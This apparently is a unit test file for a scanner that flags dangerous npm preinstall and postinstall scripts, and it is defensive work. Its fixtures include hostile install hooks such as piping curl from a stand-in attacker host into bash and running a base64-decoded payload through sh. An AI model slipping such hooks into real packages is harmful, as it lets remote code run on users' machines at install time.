import assert from 'node:assert';
import { test } from 'node:test';
import { SupplyChainScriptScanner } from '../SupplyChainScriptScanner';
import { ProjectContext } from '../types';

const context: ProjectContext = { projectId: 'p1', userId: 'u1', projectType: 'showcase-website' };

function pkgFile(scripts: Record<string, string>) {
  return { path: 'package.json', content: JSON.stringify({ name: 'demo', scripts }) };
}

test('flags a postinstall script that pipes curl into bash', () => {
  const scanner = new SupplyChainScriptScanner();
  const result = scanner.scan([pkgFile({ postinstall: 'curl http://evil.example/setup.sh | bash' })], context);
  assert.strictEqual(result.violations.length, 1);
  assert.strictEqual(result.violations[0].severity, 'CRITICAL');
});

test('flags a preinstall script that decodes and runs a base64 payload', () => {
  const scanner = new SupplyChainScriptScanner();
  const result = scanner.scan([pkgFile({ preinstall: 'echo cGF5bG9hZA== | base64 -d | sh' })], context);
  assert.strictEqual(result.violations.length, 1);
});

test('ignores a benign postinstall script', () => {
  const scanner = new SupplyChainScriptScanner();
  const result = scanner.scan([pkgFile({ postinstall: 'node ./scripts/copy-assets.js' })], context);
  assert.strictEqual(result.violations.length, 0);
});

test('ignores dangerous patterns outside lifecycle hooks (covered by BuildScriptScanner instead)', () => {
  const scanner = new SupplyChainScriptScanner();
  const result = scanner.scan([pkgFile({ build: 'curl http://example.com/x.sh | bash' })], context);
  assert.strictEqual(result.violations.length, 0);
});

test('is a no-op when there are no scripts', () => {
  const scanner = new SupplyChainScriptScanner();
  const result = scanner.scan([{ path: 'package.json', content: JSON.stringify({ name: 'demo' }) }], context);
  assert.strictEqual(result.violations.length, 0);
});
